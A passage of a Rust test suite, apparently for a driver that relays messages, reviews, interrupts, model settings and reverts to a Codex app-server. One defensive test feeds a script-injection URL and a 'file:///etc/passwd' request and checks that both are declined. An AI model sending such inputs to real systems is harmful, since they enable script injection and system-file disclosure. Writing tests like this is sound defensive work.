fn a_page_not_on_the_web_is_turned_down_unasked() {
    for url in [
        "javascript:alert(1)",
        "file:///etc/passwd",
        "https://",
        "not a page",
    ] {
        let mut driver = ready();
        turn(&mut driver, M1);
        let reading = read(&mut driver, page_request(33, url));
        assert!(
            !reading
                .events
                .iter()
                .any(|event| matches!(event, Event::PermissionAsked { .. })),
            "{url}"
        );
        let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
        assert_eq!(line["result"]["action"], "decline", "{url}");
    }
}

#[test]
fn a_request_settled_elsewhere_is_withdrawn_and_one_left_at_the_end_answered_no() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[
            server_request(
                0,
                "item/fileChange/requestApproval",
                json!({"turnId": "turn-1", "itemId": "a"}),
            ),
            server_request(
                1,
                "item/tool/requestUserInput",
                json!({"turnId": "turn-1", "itemId": "b", "questions": []}),
            ),
        ],
    );
    let out = events(
        &mut driver,
        &[notification(
            "serverRequest/resolved",
            json!({"threadId": THREAD, "requestId": 0}),
        )],
    );
    assert_eq!(
        out,
        [Event::Withdrawn {
            request: key(&driver, "0")
        }]
    );
    let reading = read(&mut driver, completed("interrupted"));
    assert_eq!(
        reading.events[0],
        Event::Withdrawn {
            request: key(&driver, "1")
        }
    );
    let line: Value = serde_json::from_str(&reading.writes[0]).unwrap();
    assert_eq!(line, json!({"id": 1, "result": {"answers": {}}}));
    assert!(matches!(
        reading.events[1],
        Event::TurnEnded {
            outcome: Outcome::Interrupted,
            error: None,
            ..
        }
    ));
}

#[test]
fn a_turn_ends_with_how_why_and_its_own_usage() {
    let mut driver = ready();
    let usage = |total: u64, last: u64| {
        notification(
            "thread/tokenUsage/updated",
            json!({"threadId": THREAD, "turnId": "turn-1", "tokenUsage": {
                "total": {"inputTokens": total, "cachedInputTokens": total / 2, "outputTokens": 5,
                          "reasoningOutputTokens": 2, "totalTokens": total + 5},
                "last": {"inputTokens": last, "cachedInputTokens": 0, "outputTokens": 5,
                         "reasoningOutputTokens": 2, "totalTokens": last + 5},
                "modelContextWindow": 258400}}),
        )
    };
    turn(&mut driver, M1);
    let out = events(&mut driver, &[usage(100, 100), completed("completed")]);
    assert_eq!(
        out[0],
        Event::Context {
            used: Some(105),
            size: Some(258400)
        }
    );
    let Event::TurnEnded {
        outcome: Outcome::Done,
        usage: Some(first),
        duration_ms: Some(547),
        total_cost_usd: None,
        ..
    } = &out[1]
    else {
        panic!("{out:?}");
    };
    assert_eq!(first.input_tokens, 100, "a fresh thread: the turn's lasts");

    // The next turn's own usage is what the total grew by.
    turn(&mut driver, M2);
    let out = events(
        &mut driver,
        &[
            usage(300, 200),
            usage(300, 200),
            notification(
                "error",
                json!({"threadId": THREAD, "turnId": "turn-1", "willRetry": false,
                       "error": {"message": "stream ended", "codexErrorInfo": "other"}}),
            ),
            completed("failed"),
        ],
    );
    assert_eq!(out.len(), 2, "the same context is told once: {out:?}");
    let Event::TurnEnded {
        outcome: Outcome::Failed,
        error: Some(error),
        usage: Some(usage),
        ..
    } = &out[1]
    else {
        panic!("{out:?}");
    };
    assert_eq!(error, "stream ended", "what the agent said before the end");
    assert_eq!(
        usage,
        &Usage {
            input_tokens: 200,
            cached_tokens: 100,
            output_tokens: 0,
            reasoning_tokens: 0
        }
    );

    // The turn's own error is its reason when it has one.
    let mut driver = ready();
    turn(&mut driver, M1);
    let out = events(
        &mut driver,
        &[notification(
            "turn/completed",
            json!({"turn": {"id": "turn-1", "status": "failed",
                   "error": {"message": "Usage limit", "additionalDetails": "try later"}}}),
        )],
    );
    assert!(
        matches!(&out[0], Event::TurnEnded { error: Some(e), .. } if e == "Usage limit: try later")
    );
}

#[test]
fn a_retry_is_told_and_an_unauthorized_one_says_signed_out_once() {
    let mut driver = ready();
    turn(&mut driver, M1);
    let retry = |n: u64| {
        notification(
            "error",
            json!({"threadId": THREAD, "turnId": "turn-1", "willRetry": true,
                   "error": {"message": format!("Reconnecting... {n}/5"),
                             "codexErrorInfo": {"responseStreamDisconnected": {"httpStatusCode": 401}}}}),
        )
    };
    let out = events(&mut driver, &[retry(2), retry(3)]);
    assert!(matches!(
        &out[0],
        Event::Error {
            kind: ErrorKind::NotLoggedIn,
            ..
        }
    ));
    assert_eq!(
        out[1],
        Event::Retrying {
            message: "Reconnecting... 2/5".into(),
            attempt: Some(2),
            attempts: Some(5)
        }
    );
    assert!(matches!(
        &out[2],
        Event::Retrying {
            attempt: Some(3),
            ..
        }
    ));
    assert_eq!(out.len(), 3);
    assert_eq!(attempts("try again"), (None, None));
}

#[test]
fn a_message_is_steered_into_the_turn_that_runs_and_taken_once_codex_answers() {
    let mut driver = ready();
    // No turn: nothing to steer into.
    assert!(driver.steer(M2, "and this", &[]).is_err());
    turn(&mut driver, M1);
    let line: Value = serde_json::from_str(&driver.steer(M2, "and this", &[]).unwrap()).unwrap();
    assert_eq!(line["method"], "turn/steer");
    assert_eq!(
        line["params"],
        json!({
            "threadId": THREAD,
            "input": [{"type": "text", "text": "and this", "text_elements": []}],
            "clientUserMessageId": M2,
            "expectedTurnId": "turn-1",
        })
    );
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "result": {"turnId": "turn-1"}}),
    );
    assert_eq!(
        reading.events,
        [Event::message(M2, MessageState::Taken, None)]
    );

    // One Codex will not take goes back to wait, with Codex's words.
    let line: Value = serde_json::from_str(&driver.steer(M1, "again", &[]).unwrap()).unwrap();
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "error": {"code": -32600, "message": "turn is not steerable"}}),
    );
    assert!(reading.events.is_empty());
    assert_eq!(
        reading.unsteered,
        [(M1.to_string(), Some("turn is not steerable".to_string()))]
    );
}

/// The answer to the skills read a ready session asked for, with one
/// skill for the project.
fn skills_listed(driver: &mut AppServer, id: &Value) -> Vec<Event> {
    events(
        driver,
        &[
            json!({"id": id, "result": {"data": [{"cwd": "/work/demo", "errors": [], "skills": [
                {"name": "release", "path": "/work/demo/.agents/skills/release/SKILL.md",
                 "description": "Cut a release", "enabled": true, "scope": "repo"}
            ]}]}}),
        ],
    )
}

#[test]
fn a_ready_session_lists_codex_s_commands_and_then_the_project_s_skills() {
    let mut driver = fresh();
    let (lines, out) = handshake(
        &mut driver,
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true}),
    );
    let Some(Event::Ready { commands, .. }) = out.iter().find(|e| matches!(e, Event::Ready { .. }))
    else {
        panic!("not ready: {out:?}");
    };
    let names: Vec<_> = commands.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["compact", "rename", "review"]);
    let asked = lines
        .iter()
        .find(|line| line["method"] == "skills/list")
        .expect("skills asked for");
    assert_eq!(asked["params"], json!({"cwds": ["/work/demo"]}));
    let out = skills_listed(&mut driver, &asked["id"]);
    let [Event::Commands { commands }] = out.as_slice() else {
        panic!("{out:?}");
    };
    let names: Vec<_> = commands.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, ["compact", "rename", "review", "release"]);
    assert!(commands[3].skill);

    // A change Codex reports asks for them again.
    let reading = read(&mut driver, notification("skills/changed", json!({})));
    let again = written(&reading.writes);
    assert_eq!(again[0]["method"], "skills/list");
    // A list that fails keeps what was listed.
    let out = events(
        &mut driver,
        &[json!({"id": again[0]["id"], "error": {"code": -32601, "message": "no"}})],
    );
    assert!(out.is_empty());
}

#[test]
fn a_message_that_starts_with_a_skill_goes_with_the_skill_s_file() {
    let mut driver = fresh();
    let (lines, _) = handshake(
        &mut driver,
        json!({"account": {"type": "chatgpt", "email": null, "planType": "plus"},
               "requiresOpenaiAuth": true}),
    );
    let asked = lines
        .iter()
        .find(|line| line["method"] == "skills/list")
        .unwrap();
    skills_listed(&mut driver, &asked["id"]);
    let line: Value =
        serde_json::from_str(&driver.message(M1, "/release 1.2.0", &[]).unwrap()).unwrap();
    assert_eq!(line["method"], "turn/start");
    assert_eq!(
        line["params"]["input"],
        json!([
            {"type": "text", "text": "/release 1.2.0", "text_elements": []},
            {"type": "skill", "name": "release",
             "path": "/work/demo/.agents/skills/release/SKILL.md"}
        ])
    );
    // A slash and a name Codex did not list goes as words alone.
    events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}}),
            completed("completed"),
        ],
    );
    let line: Value =
        serde_json::from_str(&driver.message(M2, "/etc is odd", &[]).unwrap()).unwrap();
    assert_eq!(line["params"]["input"].as_array().unwrap().len(), 1);
}

#[test]
fn rename_names_the_thread_in_a_turn_of_its_own() {
    let mut driver = ready();
    let line: Value =
        serde_json::from_str(&driver.message(M1, "/rename Fix the login", &[]).unwrap()).unwrap();
    assert_eq!(line["method"], "thread/name/set");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "name": "Fix the login"})
    );
    let out = events(&mut driver, &[json!({"id": line["id"], "result": {}})]);
    assert_eq!(
        out,
        [
            Event::TurnStarted {
                messages: vec![M1.into()]
            },
            Event::Titled {
                title: "Fix the login".into()
            },
            Event::TurnEnded {
                outcome: Outcome::Done,
                error: None,
                total_cost_usd: None,
                duration_ms: None,
                usage: None,
                activity: None,
            },
        ]
    );

    // One Codex refuses is dropped with its words, and one with no name
    // is refused before it goes.
    let line: Value =
        serde_json::from_str(&driver.message(M2, "/rename Again", &[]).unwrap()).unwrap();
    let out = events(
        &mut driver,
        &[json!({"id": line["id"], "error": {"code": -32600, "message": "no thread"}})],
    );
    assert_eq!(
        out,
        [Event::message(
            M2,
            MessageState::Dropped,
            Some("no thread".into())
        )]
    );
    assert!(driver.message(M2, "/rename  ", &[]).is_err());

    // While a turn runs it waits for the turn to end.
    turn(&mut driver, M1);
    assert!(driver.steer(M2, "/rename Later", &[]).is_err());
}

/// Asks for a review, and gives the line it writes and the events the
/// window is told at once.
fn review(driver: &mut AppServer, target: ReviewTarget) -> (Value, Vec<Event>) {
    match driver.control(&Control::Review { target }) {
        Ok(Sending::Begun { line, events }) => (serde_json::from_str(&line).unwrap(), events),
        other => panic!("a review begins a turn: {other:?}"),
    }
}

/// The events of a turn's course: its start and end, and the review's.
fn course(out: Vec<Event>) -> Vec<Event> {
    out.into_iter()
        .filter(|event| {
            matches!(
                event,
                Event::TurnStarted { .. }
                    | Event::TurnEnded { .. }
                    | Event::ReviewStarted { .. }
                    | Event::Reviewed { .. }
                    | Event::Text { .. }
            )
        })
        .collect()
}

fn ended(outcome: Outcome, error: Option<&str>) -> Event {
    Event::TurnEnded {
        outcome,
        error: error.map(str::to_string),
        total_cost_usd: None,
        duration_ms: Some(547),
        usage: None,
        activity: None,
    }
}

#[test]
fn a_review_is_a_turn_of_its_own_told_as_it_goes_with_the_review_at_its_end() {
    let mut driver = ready();
    let (line, told) = review(&mut driver, ReviewTarget::UncommittedChanges);
    assert_eq!(line["method"], "review/start");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "delivery": "inline",
               "target": {"type": "uncommittedChanges"}})
    );
    assert_eq!(told, [Event::TurnStarted { messages: vec![] }]);
    let entered = json!({"type": "enteredReviewMode", "id": "r-1", "review": "current changes"});
    let exited = json!({"type": "exitedReviewMode", "id": "r-2",
                        "review": "[P1] Names with commas break the row"});
    let out = events(
        &mut driver,
        &[
            json!({"id": line["id"], "result": {"reviewThreadId": THREAD,
                   "turn": {"id": "turn-1", "status": "inProgress", "items": []}}}),
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
            ),
            item("item/started", entered.clone()),
            item("item/completed", entered),
            item("item/started", exited.clone()),
            item("item/completed", exited),
            // Codex says the review again as an agent message.
            item(
                "item/started",
                json!({"type": "agentMessage", "id": "m-1", "text": ""}),
            ),
            notification(
                "item/agentMessage/delta",
                json!({"threadId": THREAD, "turnId": "turn-1", "itemId": "m-1",
                       "delta": "[P1] Names with commas break the row"}),
            ),
            item(
                "item/completed",
                json!({"type": "agentMessage", "id": "m-1",
                       "text": "[P1] Names with commas break the row"}),
            ),
            completed("completed"),
        ],
    );
    assert_eq!(
        course(out),
        [
            Event::ReviewStarted {
                target: "current changes".into()
            },
            Event::Reviewed {
                review: "[P1] Names with commas break the row".into()
            },
            ended(Outcome::Done, None),
        ],
        "the start was told already, each bracket once, and the message that says the review again not at all"
    );

    // Once it is over another can be asked for.
    let (line, _) = review(&mut driver, ReviewTarget::UncommittedChanges);
    assert_eq!(line["method"], "review/start");
}

#[test]
fn a_review_stopped_or_refused_tells_no_review() {
    let mut driver = ready();
    let (line, _) = review(
        &mut driver,
        ReviewTarget::BaseBranch {
            branch: "main".into(),
        },
    );
    assert_eq!(
        line["params"]["target"],
        json!({"type": "baseBranch", "branch": "main"})
    );
    let out = events(
        &mut driver,
        &[
            notification(
                "turn/started",
                json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
            ),
            item(
                "item/completed",
                json!({"type": "enteredReviewMode", "id": "r-1", "review": "changes against 'main'"}),
            ),
            item(
                "item/completed",
                json!({"type": "exitedReviewMode", "id": "r-2", "review": "Reviewer failed to output a response."}),
            ),
            item(
                "item/completed",
                json!({"type": "agentMessage", "id": "m-1",
                       "text": "Review was interrupted. Please re-run /review and wait for it to complete."}),
            ),
            completed("interrupted"),
        ],
    );
    assert_eq!(
        course(out),
        [
            Event::ReviewStarted {
                target: "changes against 'main'".into()
            },
            ended(Outcome::Interrupted, None),
        ]
    );

    // Codex refusing the review ends the turn the window was told of.
    let (line, _) = review(
        &mut driver,
        ReviewTarget::Commit {
            sha: "4e1a9c2".into(),
            title: None,
        },
    );
    let out = events(
        &mut driver,
        &[json!({"id": line["id"], "error": {"code": -32600, "message": "no such commit"}})],
    );
    assert_eq!(
        out,
        [Event::TurnEnded {
            outcome: Outcome::Failed,
            error: Some("Codex did not start the review: no such commit".into()),
            total_cost_usd: None,
            duration_ms: None,
            usage: None,
            activity: None,
        }]
    );
}

#[test]
fn a_review_waits_for_a_session_at_rest_and_a_target_with_something_in_it() {
    let mut driver = fresh();
    assert!(driver
        .control(&Control::Review {
            target: ReviewTarget::UncommittedChanges
        })
        .is_err());
    let mut driver = ready();
    assert!(driver
        .control(&Control::Review {
            target: ReviewTarget::Custom {
                instructions: " ".into()
            }
        })
        .is_err());
    turn(&mut driver, M1);
    assert_eq!(
        driver
            .control(&Control::Review {
                target: ReviewTarget::UncommittedChanges
            })
            .unwrap_err(),
        "a turn runs"
    );
}

#[test]
fn a_review_stopped_before_codex_starts_it_is_stopped_once_it_does() {
    let mut driver = ready();
    review(&mut driver, ReviewTarget::UncommittedChanges);
    assert!(matches!(
        driver.control(&Control::Interrupt),
        Ok(Sending::Local { .. })
    ));
    let out = read(
        &mut driver,
        notification(
            "turn/started",
            json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "inProgress", "items": []}}),
        ),
    );
    assert!(out.events.is_empty(), "{:?}", out.events);
    let writes = written(&out.writes);
    assert_eq!(writes.len(), 1);
    assert_eq!(writes[0]["method"], "turn/interrupt");
}

#[test]
fn a_thread_s_system_error_in_a_turn_is_left_to_the_turn_s_end() {
    let system_error = notification(
        "thread/status/changed",
        json!({"threadId": THREAD, "status": {"type": "systemError"}}),
    );
    let failed = |error: Value| {
        notification(
            "turn/completed",
            json!({"threadId": THREAD, "turn": {"id": "turn-1", "status": "failed",
                   "items": [], "itemsView": "notLoaded", "error": error, "durationMs": 16075}}),
        )
    };
    // As Codex ends a turn whose request failed for good: the thread's
    // status, the error, then the turn with the same error.
    let mut driver = ready();
    turn(&mut driver, M1);
    let why = "unexpected status 500 Internal Server Error, url: https://api.example/v1/responses";
    let out = events(
        &mut driver,
        &[
            system_error.clone(),
            notification(
                "error",
                json!({"threadId": THREAD, "turnId": "turn-1", "willRetry": false,
                       "error": {"message": why, "additionalDetails": null,
                                 "codexErrorInfo": {"httpConnectionFailed": {"httpStatusCode": 500}}}}),
            ),
            failed(json!({"message": why, "additionalDetails": null,
                          "codexErrorInfo": {"httpConnectionFailed": {"httpStatusCode": 500}}})),
        ],
    );
    assert!(
        matches!(&out[..], [Event::TurnEnded { outcome: Outcome::Failed, error: Some(e), .. }] if e == why),
        "{out:?}"
    );

    // A turn that fails with nothing more to say says that much.
    turn(&mut driver, M2);
    let out = events(&mut driver, &[system_error.clone(), failed(Value::Null)]);
    assert!(
        matches!(&out[..], [Event::TurnEnded { error: Some(e), .. }] if e == SYSTEM_ERROR),
        "{out:?}"
    );

    // Outside a turn there is no end to say it, so it is told.
    let out = events(&mut driver, &[system_error]);
    assert!(
        matches!(&out[..], [Event::Error { kind: ErrorKind::Agent, message }] if message == SYSTEM_ERROR),
        "{out:?}"
    );
}

#[test]
fn an_interrupt_names_the_turn_or_waits_for_it() {
    let mut driver = ready();
    // No turn: nothing to stop.
    assert!(matches!(
        driver.control(&Control::Interrupt).unwrap(),
        Sending::Local { .. }
    ));
    turn(&mut driver, M1);
    let Sending::Request { line, key } = driver.control(&Control::Interrupt).unwrap() else {
        panic!("a request");
    };
    let line: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(line["method"], "turn/interrupt");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "turnId": "turn-1"})
    );
    let reading = read(&mut driver, json!({"id": line["id"], "result": {}}));
    assert_eq!(reading.replies, [(key, Ok(json!({})))]);
    events(&mut driver, &[completed("interrupted")]);

    // A turn on its way is stopped as soon as it has an id.
    let sent: Value = serde_json::from_str(&driver.message(M2, "go", &[]).unwrap()).unwrap();
    assert!(matches!(
        driver.control(&Control::Interrupt).unwrap(),
        Sending::Local { .. }
    ));
    let reading = read(
        &mut driver,
        json!({"id": sent["id"], "result": {"turn": {"id": "turn-2"}}}),
    );
    let writes = written(&reading.writes);
    assert_eq!(writes[0]["method"], "turn/interrupt");
    assert_eq!(writes[0]["params"]["turnId"], "turn-2");
}

#[test]
fn an_effort_set_to_none_runs_at_the_model_s_default_and_a_missing_one_is_kept() {
    let mut driver = ready();
    let update = |driver: &mut AppServer, settings: Value| {
        events(
            driver,
            &[notification(
                "thread/settings/updated",
                json!({"threadId": THREAD, "threadSettings": settings}),
            )],
        )
    };
    let at = |effort: &str| Event::Configured {
        model: Some("gpt-a".into()),
        mode: Some("auto".into()),
        effort: Some(effort.into()),
        efforts: vec!["low".into(), "medium".into(), "high".into()],
    };
    assert_eq!(update(&mut driver, json!({"effort": "high"})), [at("high")]);
    // Said nothing of the effort: it stays.
    assert_eq!(update(&mut driver, json!({"model": "gpt-a"})), []);
    // Set to none: the model's own default, which the chip follows.
    assert_eq!(update(&mut driver, json!({"effort": null})), [at("medium")]);
    assert_eq!(update(&mut driver, json!({"effort": null})), []);
    // To another model with none: that model's default.
    assert_eq!(
        update(&mut driver, json!({"model": "gpt-b", "effort": null})),
        [Event::Configured {
            model: Some("gpt-b".into()),
            mode: Some("auto".into()),
            effort: Some("minimal".into()),
            efforts: vec!["minimal".into()],
        }]
    );
}

#[test]
fn model_effort_and_mode_are_settled_here_and_go_with_the_next_turn() {
    let mut driver = ready();
    let configured = |sending: Sending| match sending {
        Sending::Local { events, .. } => events,
        other => panic!("{other:?}"),
    };
    let out = configured(driver.control(&Control::SetModel("gpt-b".into())).unwrap());
    // The effort the new model takes in place of one it does not, and
    // Codex's own settings for the new model.
    assert!(matches!(out[1], Event::AgentSettings { .. }));
    assert_eq!(
        out[..1],
        [Event::Configured {
            model: Some("gpt-b".into()),
            mode: Some("auto".into()),
            effort: Some("minimal".into()),
            efforts: vec!["minimal".into()],
        }]
    );
    assert!(driver
        .control(&Control::SetModel("no-such".into()))
        .is_err());
    assert!(driver.control(&Control::SetEffort("high".into())).is_err());
    assert!(driver.control(&Control::SetMode("default".into())).is_err());
    configured(
        driver
            .control(&Control::SetMode("full-access".into()))
            .unwrap(),
    );

    let line: Value = serde_json::from_str(&driver.message(M1, "go", &[]).unwrap()).unwrap();
    let params = &line["params"];
    assert_eq!(params["model"], "gpt-b");
    assert_eq!(params["effort"], "minimal");
    assert_eq!(params["approvalPolicy"], "never");
    assert_eq!(params["sandboxPolicy"], json!({"type": "dangerFullAccess"}));
    events(
        &mut driver,
        &[json!({"id": line["id"], "result": {"turn": {"id": "turn-1"}}})],
    );
    events(&mut driver, &[completed("completed")]);
    // Model changes are taken; Full access reasserts its policy each turn.
    let line: Value = serde_json::from_str(&driver.message(M2, "go", &[]).unwrap()).unwrap();
    assert!(line["params"].get("model").is_none());
    assert_eq!(
        line["params"]["sandboxPolicy"],
        json!({"type": "dangerFullAccess"})
    );
    assert_eq!(line["params"]["approvalPolicy"], "never");

    // What the agent says it runs on is told as it changes.
    let out = events(
        &mut driver,
        &[notification(
            "thread/settings/updated",
            json!({"threadId": THREAD, "threadSettings": {"model": "gpt-a", "effort": "high",
                   "approvalPolicy": {"granular": {"rules": true}}, "sandboxPolicy": {"type": "readOnly"}}}),
        )],
    );
    assert_eq!(
        out,
        [Event::Configured {
            model: Some("gpt-a".into()),
            mode: Some("granular, read-only".into()),
            effort: Some("high".into()),
            efforts: vec!["low".into(), "medium".into(), "high".into()],
        }]
    );
}

fn revert(driver: &mut AppServer, turn: &str) -> Result<(Value, String), String> {
    match driver.control(&Control::Revert { turn: turn.into() })? {
        Sending::Request { line, key } => Ok((serde_json::from_str(&line).unwrap(), key)),
        _ => panic!("a request"),
    }
}

#[test]
fn a_thread_goes_back_to_before_a_turn_in_the_running_process() {
    let mut driver = ready();
    let (line, key) = revert(&mut driver, "turn-2").unwrap();
    assert_eq!(line["method"], "thread/revert");
    assert_eq!(
        line["params"],
        json!({"threadId": THREAD, "beforeTurnId": "turn-2"})
    );
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "result": {"thread": {"id": THREAD, "turns": []},
               "turnsBackwardsCursor": null, "itemsBackwardsCursor": null}}),
    );
    assert_eq!(reading.replies, [(key, Ok(Value::Null))]);
    // What Codex says of it meanwhile is nothing the window draws.
    assert!(events(
        &mut driver,
        &[
            notification(
                "thread/status/changed",
                json!({"threadId": THREAD, "status": {"type": "notLoaded"}})
            ),
            notification(
                "thread/status/changed",
                json!({"threadId": THREAD, "status": {"type": "idle"}})
            ),
            notification("thread/reverted", json!({"threadId": THREAD})),
        ],
    )
    .is_empty());
    // Codex's refusal is the answer.
    let (line, key) = revert(&mut driver, "nope").unwrap();
    let reading = read(
        &mut driver,
        json!({"id": line["id"], "error": {"code": -32600, "message": "turn not found"}}),
    );
    assert_eq!(reading.replies, [(key, Err("turn not found".into()))]);
    // Codex puts no files back.
    assert_eq!(
        driver
            .control(&Control::RewindFiles {
                message: "m".into(),
                dry_run: true
            })
            .err()
            .as_deref(),
        Some(NO_FILES)
    );
    // Not while a turn runs.
    turn(&mut driver, "11111111-1111-4111-8111-111111111111");
    assert_eq!(revert(&mut driver, "turn-1").unwrap_err(), "a turn runs");
}

#[test]
fn a_thread_kept_in_the_older_format_or_not_at_all_says_it_cannot_go_back() {
    for (thread, why) in [
        (
            json!({"id": THREAD, "historyMode": "legacy", "ephemeral": false}),
            OLDER,
        ),
        (
            json!({"id": THREAD, "historyMode": "paginated", "ephemeral": true}),
            UNKEPT,
        ),
    ] {
        let mut driver = fresh();
        let mut started = thread_started();
        started["thread"] = thread;
        handshake_with(
            &mut driver,
            json!({"account": {"type": "chatgpt"}, "requiresOpenaiAuth": true}),
            started,
        );
        assert_eq!(revert(&mut driver, "turn-1").unwrap_err(), why);
    }
    // A Codex that says nothing of the thread's format is older than the
    // one that reverts.
    let mut driver = fresh();
    let mut started = thread_started();
    started["thread"] = json!({"id": THREAD});
    handshake_with(
        &mut driver,
        json!({"account": {"type": "chatgpt"}, "requiresOpenaiAuth": true}),
        started,
    );
    assert_eq!(revert(&mut driver, "turn-1").unwrap_err(), UNTOLD);
}

#[test]
fn compaction_with_instructions_is_refused() {
    let mut driver = ready();
    let refused = driver.control(&Control::Compact {
        instructions: Some("keep the notes".into()),
    });
    assert!(refused.is_err(), "Codex's compaction takes none");
}

#[test]
fn compaction_asked_for_is_a_turn_of_the_agent_s_own() {
    let mut driver = ready();
    let Sending::Request { line, key } = driver
        .control(&Control::Compact { instructions: None })
        .unwrap()
    else {
        panic!("a request");
    };
    let line: Value = serde_json::from_str(&line).unwrap();
    assert_eq!(line["method"], "thread/compact/start");
    assert_eq!(line["params"], json!({"threadId": THREAD}));
    let reading = read(&mut driver, json!({"id": line["id"], "result": {}}));
    assert_eq!(reading.replies, [(key, Ok(json!({})))]);
    let out = events(
        &mut driver,
        &[
            notification("turn/started", json!({"turn": {"id": "turn-c"}})),
            item(
                "item/started",
                json!({"type": "contextCompaction", "id": "cc"}),
            ),
            item(
                "item/completed",
                json!({"type": "contextCompaction", "id": "cc"}),
            ),
            notification(
                "turn/completed",
                json!({"turn": {"id": "turn-c", "status": "completed"}}),
            ),
        ],
    );
    assert_eq!(out[0], Event::TurnStarted { messages: vec![] });
    assert_eq!(out[1], Event::Compacting);
    assert_eq!(
        out[2],
        Event::Compacted {
            reason: Some(CompactReason::Asked),
            tokens_before: None,
            tokens_after: None
        }
    );
    // One the agent does by itself is for a full window.
    let out = events(
        &mut driver,
        &[
            item(
                "item/started",
                json!({"type": "contextCompaction", "id": "c2"}),
            ),
            item(
                "item/completed",
                json!({"type": "contextCompaction", "id": "c2"}),
            ),
        ],
    );
    assert!(matches!(
        out[1],
        Event::Compacted {
            reason: Some(CompactReason::Full),
            ..
        }
    ));
}

#[test]
fn notices_are_told_apart_from_errors_and_turns() {
    let mut driver = ready();
    let out = events(
        &mut driver,
        &[
            notification("warning", json!({"message": "Model metadata missing"})),
            notification(
                "deprecationNotice",
                json!({"summary": "Full-history hydration is deprecated", "details": "use excludeTurns"}),
            ),
            notification(
                "configWarning",
                json!({"summary": "Unknown key", "details": null}),
            ),
            notification(
                "model/rerouted",
                json!({"fromModel": "gpt-a", "toModel": "gpt-b", "reason": "highRiskCyberActivity"}),
            ),
            notification(
                "model/rerouted",
                json!({"fromModel": "gpt-b", "toModel": "gpt-unlisted"}),
            ),
            notification(
                "mcpServer/startupStatus/updated",
                json!({"name": "docs", "status": "failed", "error": "no such command"}),
            ),
            notification(
                "mcpServer/startupStatus/updated",
                json!({"name": "docs", "status": "ready"}),
            ),
            notification("warning", json!({"message": "  "})),
        ],
    );
    let said: Vec<&str> = out
        .iter()
        .map(|event| match event {
            Event::Notice {
                level: NoticeLevel::Warning,
                message,
                ..
            } => message.as_str(),
            other => panic!("{other:?}"),
        })
        .collect();
    assert_eq!(
        said,
        [
            "Model metadata missing",
            "Full-history hydration is deprecated: use excludeTurns",
            "Unknown key",
            "Codex moved this turn from GPT A to GPT B",
            "Codex moved this turn from GPT B to gpt-unlisted",
            "The docs MCP server could not start: no such command",
        ]
    );
}

#[test]
fn what_it_cannot_read_means_nothing() {
    let mut driver = ready();
    for line in [
        "not json",
        "[1,2,3]",
        r#"{"method":"something/new","params":{"x":1}}"#,
        r#"{"method":"item/started","params":{"item":"not an object"}}"#,
        r#"{"method":"item/completed","params":{}}"#,
        r#"{"method":"turn/started","params":{"turn":{}}}"#,
        r#"{"id":999,"result":{}}"#,
        r#"{"id":"str","result":{}}"#,
    ] {
        let reading = driver.read(line);
        assert!(reading.events.is_empty(), "{line}: {:?}", reading.events);
        assert!(reading.writes.is_empty(), "{line}");
    }
}

#[test]
fn a_completed_item_too_long_to_read_finishes_its_call_as_cut_short() {
    let mut driver = ready();
    turn(&mut driver, M1);
    events(
        &mut driver,
        &[item(
            "item/started",
            json!({"type": "commandExecution", "id": "call_big", "command": "cat big"}),
        )],
    );
    let line = r#"{"method":"item/completed","params":{"item":{"type":"commandExecution","id":"call_big","aggregatedOutput":"xxxxxxxx"#;
    driver.skipping(&line.as_bytes()[..30]);
    driver.skipping(&line.as_bytes()[30..]);
    driver.skipping(&[b'x'; 10_000]);
    let out = driver.skipped().events;
    assert_eq!(
        out,
        [Event::ToolFinished {
            call: "call_big".into(),
            parent: None,
            output: String::new(),
            error: true,
            truncated: true,
            changes: vec![],
        }]
    );
    // Any other line too long means nothing.
    driver.skipping(br#"{"method":"item/agentMessage/delta","params":{"itemId":"m","delta":"xxx"#);
    assert!(driver.skipped().events.is_empty());
}

#[test]
fn the_command_runs_the_app_server_under_the_account_s_home() {
    let dir = crate::scratch::Scratch::new("codex-command");
    let codex = dir.join(if cfg!(windows) { "codex.exe" } else { "codex" });
    crate::executable::write(&codex, b"#!/bin/sh\n").unwrap();
    let vars = HashMap::from([
        ("PATH".to_string(), dir.to_string_lossy().to_string()),
        ("CHORD_SESSION".to_string(), "the-parent".to_string()),
    ]);
    let home = PathBuf::from("/home/ada/.codex-work");
    let extras = crate::adapter::Start::new(crate::adapter::CodexStart {
        profile: vec!["model=gpt-6.1-terra".to_string()],
        ..Default::default()
    });
    let launch = Launch {
        policy: None,
        registry: crate::adapter::test_registry(),
        project: &dir,
        env: &vars,
        session: Some("thread-old"),
        token: Some("token-old"),
        resume: true,
        model: None,
        mode: Some("auto"),
        effort: None,
        config_dir: Some(&home),
        tool_server: None,
        orchestrator: false,
        instructions: None,
        start_only: false,
        resume_at: None,
        fork: None,
        reads_only: false,
        home: None,
        start: &extras,
        agent: &crate::integrated::NO_AGENT_SETTINGS,
    };
    let prepared = CODEX_APP_SERVER.command(&launch).unwrap();
    assert!(prepared.files.is_empty());
    let args: Vec<String> = prepared
        .command
        .get_args()
        .map(|arg| arg.to_string_lossy().to_string())
        .collect();
    assert_eq!(args, ["app-server", "-c", "model=gpt-6.1-terra"]);
    let (run_home, _folder) = a_run("codex-launch-hook");
    let in_run = Launch {
        home: Some(&run_home),
        token: Some("lead"),
        mode: Some("auto-review"),
        ..launch
    };
    let missing = CODEX_APP_SERVER.command(&in_run).unwrap();
    assert_eq!(missing.command.get_args().count(), args.len());
    run_daemon(&run_home);
